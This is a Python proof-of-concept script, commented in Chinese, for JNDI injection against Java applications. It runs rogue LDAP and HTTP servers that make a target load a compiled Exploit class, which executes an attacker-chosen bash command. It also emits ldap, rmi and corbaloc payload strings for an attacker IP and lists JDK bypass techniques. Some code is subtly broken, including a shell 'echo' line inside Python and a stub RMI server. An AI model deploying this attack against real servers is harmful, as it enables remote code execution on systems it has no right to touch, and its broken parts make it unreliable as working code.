#!/usr/bin/env python3
# =============================================================================
# PoC: JNDI 注入沙箱逃逸
# 场景: Java 应用接受用户输入作为 JNDI 查找参数
# 原理: 通过恶意 LDAP/RMI 服务返回恶意对象引用
#       触发远程类加载实现代码执行
# 影响: JDK < 8u191 / < 7u201 / < 6u211 (trustURLCodebase=true)
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: python3 jndi-injection.py [攻击机IP]

import sys
import os
import base64
import socket
import struct
import threading
import http.server
import subprocess
import tempfile
import time

# ==================== 颜色输出 ====================
class Color:
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    CYAN = '\033[0;36m'
    NC = '\033[0m'

def log_info(msg):  print(f"{Color.CYAN}[*]{Color.NC} {msg}")
def log_ok(msg):    print(f"{Color.GREEN}[+]{Color.NC} {msg}")
def log_warn(msg):  print(f"{Color.YELLOW}[!]{Color.NC} {msg}")
def log_error(msg): print(f"{Color.RED}[-]{Color.NC} {msg}")


# ==================== 配置 ====================
ATTACKER_IP = sys.argv[1] if len(sys.argv) > 1 else "0.0.0.0"
LDAP_PORT = 1389
HTTP_PORT = 8888
RMI_PORT = 1099


# ==================== LDAP Server (简化版) ====================
class LDAPServer:
    """
    简化的 LDAP 服务器，用于返回恶意 JNDI 引用
    当目标进行 JNDI 查找时，返回指向恶意类的引用
    """

    def __init__(self, host, port, http_url):
        self.host = host
        self.port = port
        self.http_url = http_url

    def _build_ldap_response(self, dn, attributes):
        """构建 LDAP 响应数据包"""
        # LDAP Search Result Entry
        entry = b''
        # DN
        dn_bytes = dn.encode('utf-8')
        entry += b'\x04' + self._ber_length(len(dn_bytes)) + dn_bytes

        # Attributes
        attrs = b''
        for attr_name, attr_values in attributes.items():
            attr = b''
            # 属性名
            name_bytes = attr_name.encode('utf-8')
            attr += b'\x04' + self._ber_length(len(name_bytes)) + name_bytes
            # 属性值列表
            values = b''
            for val in attr_values:
                val_bytes = val if isinstance(val, bytes) else val.encode('utf-8')
                values += b'\x04' + self._ber_length(len(val_bytes)) + val_bytes
            attr += b'\x31' + self._ber_length(len(values)) + values
            attrs += b'\x30' + self._ber_length(len(attr)) + attr

        entry += b'\x30' + self._ber_length(len(attrs)) + attrs
        return b'\x64' + self._ber_length(len(entry)) + entry

    def _ber_length(self, length):
        """BER 长度编码"""
        if length < 128:
            return struct.pack('B', length)
        elif length < 256:
            return b'\x81' + struct.pack('B', length)
        elif length < 65536:
            return b'\x82' + struct.pack('>H', length)
        else:
            return b'\x83' + struct.pack('>I', length)[1:]

    def _handle_ldap_request(self, data):
        """处理 LDAP 请求并返回恶意引用"""
        # 解析 LDAP Bind Request 或 Search Request
        # 简化处理: 返回包含恶意引用的响应

        # 恶意 JNDI 引用属性
        # javaClassName: 引用的类名
        # javaFactory: 远程类的工厂类名
        # javaCodeBase: 恶意类所在 HTTP 服务器地址
        attributes = {
            'javaClassName': ['Exploit'.encode()],
            'javaFactory': ['Exploit'.encode()],
            'javaCodeBase': [self.http_url.encode()],
            'objectClass': ['javaNamingReference'.encode()],
        }

        response = self._build_ldap_response(
            dn='dc=exploit,dc=com',
            attributes=attributes
        )
        return response

    def start(self):
        """启动 LDAP 服务器"""
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((self.host, self.port))
        server.listen(5)
        log_ok(f"LDAP 服务器启动: {self.host}:{self.port}")

        while True:
            try:
                client, addr = server.accept()
                data = client.recv(4096)
                if data:
                    response = self._handle_ldap_request(data)
                    client.send(response)
                client.close()
            except Exception as e:
                log_error(f"LDAP 处理错误: {e}")


# ==================== RMI Server (简化版) ====================
class RMIServer:
    """
    简化的 RMI 注册服务器
    返回指向远程恶意类的引用
    """

    def __init__(self, host, port, http_url):
        self.host = host
        self.port = port
        self.http_url = http_url

    def start(self):
        """启动 RMI 服务器"""
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((self.host, self.port))
        server.listen(5)
        log_ok(f"RMI 服务器启动: {self.host}:{self.port}")

        # RMI 协议握手
        magic = b'JRMI'
        version = struct.pack('>H', 0x0002)
        protocol = b'\x4b'  # StreamProtocol

        while True:
            try:
                client, addr = server.accept()
                # 读取客户端握手
                client.recv(4096)
                # 返回服务端握手
                client.send(magic + version + protocol)
                # 简化的 RMI 应答 (包含远程对象引用)
                # 实际实现需要完整的 RMI 协议栈
                client.close()
            except Exception as e:
                log_error(f"RMI 处理错误: {e}")


# ==================== HTTP Server ====================
class MaliciousHTTPHandler(http.server.SimpleHTTPRequestHandler):
    """HTTP 服务器，提供恶意 Java 类文件"""

    exploit_class = None  # 类文件内容

    def do_GET(self):
        """处理 GET 请求，返回恶意 .class 文件"""
        if self.path.endswith('.class'):
            log_ok(f"目标请求恶意类: {self.path}")
            self.send_response(200)
            self.send_header('Content-Type', 'application/octet-stream')
            self.end_headers()
            if self.exploit_class:
                self.wfile.write(self.exploit_class)
            else:
                # 返回空类
                self.wfile.write(b'\xca\xfe\xba\xbe')  # Java class magic
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format, *args):
        """自定义日志格式"""
        log_info(f"HTTP: {args[0]}")


# ==================== 恶意类生成 ====================
def generate_exploit_class(cmd):
    """
    生成恶意 Java 类
    类的构造函数或静态代码块中执行系统命令
    """
    # Java 字节码: 静态代码块中执行 Runtime.exec()
    # 这里生成一个简化版本的 .class 文件结构

    # 实际利用中需要使用 javac 编译:
    # public class Exploit {
    #     static {
    #         try {
    #             Runtime.getRuntime().exec("CMD");
    #         } catch (Exception e) {}
    #     }
    # }

    # 等价的 Java 源码
    java_source = f'''
import java.io.*;

public class Exploit {{
    static {{
        try {{
            String[] cmd = {{"/bin/bash", "-c", "{cmd}"}};
            Runtime.getRuntime().exec(cmd);
        }} catch (Exception e) {{
            e.printStackTrace();
        }}
    }}
}}
'''
    return java_source


def compile_exploit_class(java_source, output_dir):
    """编译 Java 源码为 .class 文件"""
    source_file = os.path.join(output_dir, 'Exploit.java')
    with open(source_file, 'w') as f:
        f.write(java_source)

    try:
        result = subprocess.run(
            ['javac', source_file],
            capture_output=True, text=True, timeout=10
        )
        if result.returncode == 0:
            class_file = os.path.join(output_dir, 'Exploit.class')
            if os.path.exists(class_file):
                with open(class_file, 'rb') as f:
                    return f.read()
        log_warn(f"编译失败: {result.stderr}")
    except FileNotFoundError:
        log_warn("javac 不可用，无法编译恶意类")
    except subprocess.TimeoutExpired:
        log_warn("编译超时")

    return None


# ==================== 生成 JNDI payload ====================
def generate_jndi_payloads(attacker_ip):
    """生成各种 JNDI 注入 payload"""
    log_info("生成 JNDI 注入 Payload...")

    ldap_url = f"ldap://{attacker_ip}:{LDAP_PORT}/Exploit"
    rmi_url = f"rmi://{attacker_ip}:{RMI_PORT}/Exploit"

    payloads = {}

    # Basic JNDI payload
    payloads['ldap_basic'] = ldap_url
    payloads['rmi_basic'] = rmi_url

    # 带有 bypass 的 payload
    # JDK 高版本 bypass: 使用 local ClassPath
    payloads['ldap_local_class'] = (
        f"ldap://{attacker_ip}:{LDAP_PORT}/dc=example,dc=com"
    )

    # Tomcat BeanFactory bypass (CVE-2021-xxxx)
    # 通过 BeanFactory + ELProcessor 实现本地类利用
    payloads['tomcat_beanfactory'] = (
        f"ldap://{attacker_ip}:{LDAP_PORT}/cn=tomcat_bean"
    )

    # Websphere bypass
    payloads['websphere_iiop'] = (
        f"corbaloc:iiop:{attacker_ip}:{RMI_PORT}/Exploit"
    )

    # JNDI 字符串变形
    payloads['ldap_upper'] = f"LDAP://{attacker_ip}:{LDAP_PORT}/Exploit"
    payloads['ldap_unicode'] = f"ldap://{attacker_ip}:{LDAP_PORT}/Exploit"

    return payloads


# ==================== JNDI Bypass 技术 ====================
def explain_bypasses():
    """说明各种 JNDI 注入 bypass 技术"""
    log_info("JNDI 注入 Bypass 技术:")
    print()
    print("  1. trustURLCodebase=false 绕过 (JDK >= 8u191)")
    print("     - 使用本地 ClassPath 中的类")
    print("     - Tomcat: BeanFactory + ELProcessor")
    print("     - Groovy: MethodClosure")
    print("     - Websphere: IIOP 协议")
    print()
    print("  2. 高版本 JDK 绕过")
    print("     - 利用本地 ClassLoader (URLClassLoader)")
    print("     - 利用 JNI 加载本地库")
    print("     - 结合 JRMP 反序列化")
    print()
    print("  3. LDAP 注入变种")
    print("     - 使用返回序列化对象的 LDAP 条目")
    print("     - 结合本地 gadget chain")
    print()
    print("  4. Tomcat BeanFactory 绕过")
    print("     - javax.el.ELProcessor 执行 EL 表达式")
    print("     - javax.script.ScriptEngineManager 执行 JS")
    print("     - org.apache.naming.factory.BeanFactory")
    print()


# ==================== 主函数 ====================
def main():
    print("=" * 50)
    print(" JNDI 注入沙箱逃逸 PoC")
    print(" CVE: CVE-2015-2450, CVE-2017-3241, ...")
    print("=" * 50)
    print()

    attacker_ip = sys.argv[1] if len(sys.argv) > 1 else ATTACKER_IP
    cmd = sys.argv[2] if len(sys.argv) > 2 else "id > /tmp/jndi_proof.txt"

    log_info(f"攻击机 IP: {attacker_ip}")
    log_info(f"执行命令: {cmd}")

    # 步骤1: 生成恶意类源码
    java_source = generate_exploit_class(cmd)
    log_ok("生成恶意 Java 源码")
    log_info("恶意类源码:")
    print(java_source)

    # 步骤2: 尝试编译
    tmp_dir = tempfile.mkdtemp(prefix='jndi_exploit_')
    class_bytes = compile_exploit_class(java_source, tmp_dir)

    if class_bytes:
        MaliciousHTTPHandler.exploit_class = class_bytes
        log_ok(f"恶意类编译成功 ({len(class_bytes)} bytes)")
    else:
        log_warn("恶意类编译失败，HTTP 服务器将返回空类")

    # 步骤3: 生成 payload
    payloads = generate_jndi_payloads(attacker_ip)

    print()
    echo "=== JNDI Payload ==="
    for name, payload in payloads.items():
        print(f"  {name:25s}: {payload}")
    print("====================")
    print()

    # 步骤4: 说明 bypass 技术
    explain_bypasses()

    # 步骤5: 启动服务器
    if '--serve' in sys.argv:
        log_info("启动攻击服务器...")

        # 启动 HTTP 服务器
        http_thread = threading.Thread(
            target=lambda: http.server.HTTPServer(
                ('0.0.0.0', HTTP_PORT), MaliciousHTTPHandler
            ).serve_forever(),
            daemon=True
        )
        http_thread.start()
        log_ok(f"HTTP 服务器启动: http://{attacker_ip}:{HTTP_PORT}")

        # 启动 LDAP 服务器
        ldap = LDAPServer('0.0.0.0', LDAP_PORT, f"http://{attacker_ip}:{HTTP_PORT}/")
        ldap_thread = threading.Thread(target=ldap.start, daemon=True)
        ldap_thread.start()

        log_ok("所有服务器已启动")
        log_info("按 Ctrl+C 停止")

        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            log_info("服务器已停止")
    else:
        log_info("要启动攻击服务器，添加 --serve 参数")
        log_info(f"示例: python3 {sys.argv[0]} {attacker_ip} '{cmd}' --serve")

    print()
    log_info("PoC 执行完毕")


if __name__ == "__main__":
    main()
